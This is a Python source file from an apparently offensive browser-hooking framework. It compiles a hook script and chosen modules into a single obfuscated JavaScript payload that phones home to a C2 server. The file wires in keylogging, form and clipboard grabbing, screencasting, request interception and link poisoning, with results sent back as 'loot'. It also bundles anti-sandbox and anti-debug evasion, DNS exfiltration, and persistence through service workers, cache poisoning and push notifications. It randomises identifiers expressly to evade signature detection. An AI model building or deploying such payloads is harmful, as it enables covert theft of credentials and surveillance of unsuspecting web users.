"""
Hooklet builder — compiles hook.js + selected modules into a single
self-contained JavaScript payload.

A hooklet is like a phishlet: a ready-made JS bundle that hooks the browser
and auto-runs specific modules once connected. Different hooklets = different
capabilities bundled in.
"""

from __future__ import annotations

import hashlib
import json
import logging
import re
from pathlib import Path
from typing import Any

logger = logging.getLogger("dominate.hooklet.builder")

PROJECT_ROOT = Path(__file__).resolve().parent.parent
HOOK_DIR = PROJECT_ROOT / "hook"
MODULES_DIR = PROJECT_ROOT / "modules"
HOOKLETS_DIST = PROJECT_ROOT / "hooklet_engine" / "dist"


def _read_file(path: Path) -> str:
    return path.read_text(encoding="utf-8")


def _derive_ioc_map(seed: str) -> dict[str, str]:
    """Derive per-build IOC identifiers from a seed, matching compiler.js logic."""
    def _h(purpose: str) -> str:
        return hashlib.sha256(f"{seed}:{purpose}".encode()).hexdigest()

    return {
        "_$c": "_$" + _h("config")[:4],
        "_$h": "_$" + _h("hookapi")[:4],
        "BIF.fp": _h("canvas")[:6] + ".fp",
        "__dominate_cache_marker__": "__" + _h("cache")[:12] + "__",
        "dominate-config": _h("broadcast")[:10],
        "dominate-reactivate": _h("reactivate")[:10],
        "dominate-keepalive": _h("keepalive")[:10],
    }


def _replace_iocs(code: str, ioc_map: dict[str, str]) -> str:
    """Replace IOC strings with per-build derived identifiers."""
    result = code
    for original, replacement in ioc_map.items():
        result = result.replace(original, replacement)
    return result


def _minify(code: str) -> str:
    """Basic JS minification — remove comments and collapse whitespace."""
    result = re.sub(r'/\*[\s\S]*?\*/', '', code)
    out_lines = []
    for line in result.split('\n'):
        stripped = line.strip()
        if not stripped:
            continue
        if stripped.startswith('//') and '"' not in stripped and "'" not in stripped:
            continue
        out_lines.append(stripped)
    result = '\n'.join(out_lines)
    result = re.sub(r'\n{2,}', '\n', result)
    result = re.sub(r'  +', ' ', result)
    return result


def _read_module(module_path: str) -> str | None:
    """Read a module JS file by its category/name path (e.g. 'recon/fingerprint').

    Strips the leading ``// description`` comment line so it doesn't break
    assignments like ``var _m0 = <code>;`` in the auto-run block.
    """
    js_path = MODULES_DIR / f"{module_path}.js"
    if not js_path.resolve().is_relative_to(MODULES_DIR.resolve()):
        logger.warning("Path traversal attempt blocked: %s", module_path)
        return None
    if not js_path.exists():
        logger.warning("Module not found: %s", module_path)
        return None
    code = _read_file(js_path)
    if code.startswith("//"):
        code = code.split("\n", 1)[1] if "\n" in code else ""
    return code


_PERSISTENCE_SCRIPTS = {
    "service_worker": "persistence/service_worker.js",
    "cache_poison": "persistence/cache_poison.js",
    "push_notif": "persistence/push_notif.js",
    "storage": "persistence/storage.js",
}

_ALT_COMMS_CHANNELS = {
    "xhr_poll": "comms/xhr_poll.js",
    "sse": "comms/sse.js",
    "dns_exfil": "comms/dns_exfil.js",
    "webrtc": "comms/webrtc.js",
}


def build_hooklet(
    name: str,
    c2_url: str,
    modules: list[str],
    obfuscation: int = 1,
    persistence: list[str] | None = None,
    alt_comms: str | None = None,
    seed: str | None = None,
    **kwargs,
) -> dict[str, Any]:
    """Build a hooklet JS payload.

    Args:
        name: hooklet name (used for output filename)
        c2_url: C2 server URL (e.g. https://c2.example.com)
        modules: list of module paths to embed (e.g. ["recon/fingerprint", "creds/keylogger"])
        obfuscation: 1=minify, 2=minify+morph, 3=full obfuscation
        persistence: list of persistence mechanisms to include (e.g. ["service_worker", "cache_poison"])
        alt_comms: alternative comms channel to include (e.g. "xhr_poll", "sse", "dns_exfil", "webrtc")

    Returns:
        dict with: payload (str), size (int), sha256 (str), output_path (Path), modules_embedded (list)
    """
    HOOKLETS_DIST.mkdir(parents=True, exist_ok=True)

    hook_sources = [
        "persistence/storage.js",
        "evasion/jitter.js",
        "comms/channel.js",
        "comms/websocket.js",
        "evasion/anti_sandbox.js",
        "evasion/anti_debug.js",
        "evasion/dom_blend.js",
        "runner.js",
        "hook.js",
    ]

    if alt_comms and alt_comms in _ALT_COMMS_CHANNELS:
        alt_src = _ALT_COMMS_CHANNELS[alt_comms]
        if alt_src not in hook_sources:
            hook_sources.insert(hook_sources.index("comms/websocket.js") + 1, alt_src)

    embedded_modules = []
    module_entries = []

    for mod_path in modules:
        code = _read_module(mod_path)
        if code is None:
            continue
        module_entries.append({
            "id": mod_path,
            "code": code.strip(),
            "persistent": mod_path in _PERSISTENT_MODULES,
            "category": mod_path.split("/")[0],
        })
        embedded_modules.append(mod_path)

    ws_url = c2_url
    if ws_url.startswith("http"):
        ws_url = ws_url.replace("https://", "wss://").replace("http://", "ws://")
    if "/ws" not in ws_url:
        ws_url = ws_url.rstrip("/") + "/ws"

    cfg_name = "_$c"
    if seed:
        cfg_name = _derive_ioc_map(seed)["_$c"]
    debug_flag = ",debug:true" if kwargs.get("debug") else ""
    config_block = f'(typeof window!=="undefined"?window:self).{cfg_name}={{u:{json.dumps(c2_url)},ws:{json.dumps(ws_url)}{debug_flag}}};'

    bundle = f"// Hooklet: {name}\n"
    bundle += "(function(){\n"
    bundle += config_block + "\n"

    for src in hook_sources:
        src_path = HOOK_DIR / "src" / src
        if not src_path.exists():
            logger.error("Hook source not found: %s", src_path)
            continue
        code = _read_file(src_path)
        code = re.sub(
            r'if\s*\(\s*typeof\s+module\s*!==?\s*[\'"]undefined[\'"]\s*&&\s*module\.exports\s*\)\s*\{[^}]*\}',
            '', code
        )
        bundle += code + "\n"

    persistence_scripts = []
    for p_key in (persistence or []):
        p_src = _PERSISTENCE_SCRIPTS.get(p_key)
        if not p_src:
            continue
        if p_src in hook_sources:
            persistence_scripts.append(p_key)
            continue
        p_path = HOOK_DIR / "src" / p_src
        if p_path.exists():
            p_code = _read_file(p_path)
            p_code = re.sub(
                r'if\s*\(\s*typeof\s+module\s*!==?\s*[\'"]undefined[\'"]\s*&&\s*module\.exports\s*\)\s*\{[^}]*\}',
                '', p_code
            )
            bundle += p_code + "\n"
            persistence_scripts.append(p_key)

    if module_entries:
        bundle += _build_autorun_block(module_entries)

    if persistence_scripts:
        bundle += _build_persistence_init(persistence_scripts, c2_url)

    bundle += "})();\n"

    if seed:
        ioc_map = _derive_ioc_map(seed)
        bundle = _replace_iocs(bundle, ioc_map)

    if obfuscation >= 1:
        payload = _minify(bundle)
    else:
        payload = bundle

    if obfuscation >= 2:
        payload = _morph_variables(payload)

    sha = hashlib.sha256(payload.encode()).hexdigest()
    safe_name = re.sub(r'[^a-zA-Z0-9_-]', '_', name.lower())
    output_path = HOOKLETS_DIST / f"{safe_name}.js"
    output_path.write_text(payload, encoding="utf-8")

    logger.info(
        "Built hooklet '%s': %d bytes, %d modules, sha256=%s",
        name, len(payload), len(embedded_modules), sha[:16]
    )

    return {
        "payload": payload,
        "size": len(payload),
        "sha256": sha,
        "output_path": str(output_path),
        "modules_embedded": embedded_modules,
    }


def _build_autorun_block(entries: list[dict]) -> str:
    """Build the auto-run JS block that executes embedded modules directly.

    Embeds modules as actual function expressions instead of strings,
    avoiding new Function() / eval() which are blocked by Trusted Types CSP.
    """
    b = "\n// === Auto-run modules ===\n"
    b += "(function() {\n"
    b += "  var G = typeof window !== 'undefined' ? window : self;\n"
    b += "  function _wait(cb, n) {\n"
    b += "    if (G._$h && G._$h.channel && G._$h.channel.isConnected()) { cb(G._$h.channel); return; }\n"
    b += "    if ((n || 0) > 100) return;\n"
    b += "    setTimeout(function() { _wait(cb, (n||0)+1); }, 200);\n"
    b += "  }\n"
    b += "  _wait(function(ch) {\n"
    b += "    function _loot(mid, cat, d) {\n"
    b += "      ch.send({ type: 'loot', sid: ch._sessionId, category: cat, source: mid, data: d });\n"
    b += "    }\n"

    for i, entry in enumerate(entries):
        mid = entry["id"]
        cat = entry["category"]
        code = entry["code"]

        b += f"    var _m{i} = {code};\n"
        safe_mid = json.dumps(mid)
        safe_cat = json.dumps(cat)
        if entry["persistent"]:
            b += f'    _m{i}({{}}, function(d) {{ _loot({safe_mid}, {safe_cat}, d); }}).catch(function() {{}});\n'
        else:
            b += f'    _m{i}({{}}, function(d) {{ _loot({safe_mid}, {safe_cat}, d); }}).then(function(r) {{\n'
            b += f'      if (r) _loot({safe_mid}, {safe_cat}, r);\n'
            b += f"    }}).catch(function() {{}});\n"

    b += "  });\n"
    b += "})();\n"
    return b


def _build_persistence_init(scripts: list[str], c2_url: str) -> str:
    """Build the JS block that initializes persistence mechanisms after hook connects."""
    b = "\n// === Persistence init ===\n"
    b += "(function() {\n"
    b += "  var G = typeof window !== 'undefined' ? window : self;\n"
    b += "  function _waitP(cb, n) {\n"
    b += "    if (G._$h && G._$h.channel && G._$h.channel.isConnected()) { cb(); return; }\n"
    b += "    if ((n || 0) > 100) return;\n"
    b += "    setTimeout(function() { _waitP(cb, (n||0)+1); }, 200);\n"
    b += "  }\n"
    b += "  _waitP(function() {\n"
    b += f'    var c2 = {json.dumps(c2_url)};\n'

    if "storage" in scripts:
        b += "    if (typeof HookStorage !== 'undefined') { HookStorage.init(); }\n"

    if "service_worker" in scripts:
        b += "    if (typeof SWPersistence !== 'undefined') {\n"
        b += "      SWPersistence.install(c2, '/hook.js').catch(function(){});\n"
        b += "    }\n"

    if "cache_poison" in scripts:
        b += "    if (typeof CachePoison !== 'undefined') {\n"
        b += "      CachePoison.init(c2 + '/hook.js', '');\n"
        b += "      CachePoison.poisonAll().catch(function(){});\n"
        b += "    }\n"

    if "push_notif" in scripts:
        b += "    if (typeof PushPersistence !== 'undefined') {\n"
        b += "      PushPersistence.init(c2, '');\n"
        b += "      PushPersistence.checkPermission().then(function(r) {\n"
        b += "        if (r.available && G._$h && G._$h.sessionId) {\n"
        b += "          PushPersistence.subscribe(G._$h.sessionId).catch(function(){});\n"
        b += "        }\n"
        b += "      }).catch(function(){});\n"
        b += "    }\n"

    b += "  });\n"
    b += "})();\n"
    return b


def _morph_variables(code: str) -> str:
    """Randomize internal variable/function names to evade signature detection."""
    import random
    import string

    used = set()

    def _rand_name(length=4):
        while True:
            name = "_" + "".join(random.choices(string.ascii_lowercase, k=length))
            if name not in used:
                used.add(name)
                return name

    targets = [
        "_handlers", "_connected", "_queue", "_sessionId", "_encKey",
        "_config", "_active", "_idCounter", "_checks", "_running",
        "_intervalId", "_detected", "_decoys", "_modules", "_comms",
        "_wait", "_loot",
    ]

    for original in targets:
        replacement = _rand_name()
        code = re.sub(r'\b' + re.escape(original) + r'\b', replacement, code)

    return code


_PERSISTENT_MODULES = {
    "creds/form_grabber",
    "creds/clipboard_monitor",
    "creds/keylogger",
    "spy/dom_watcher",
    "spy/input_mirror",
    "spy/request_intercept",
    "spy/screencast",
    "spy/tab_monitor",
    "network/http_proxy",
    "manipulate/clipboard_hijack",
    "spread/link_poison",
}
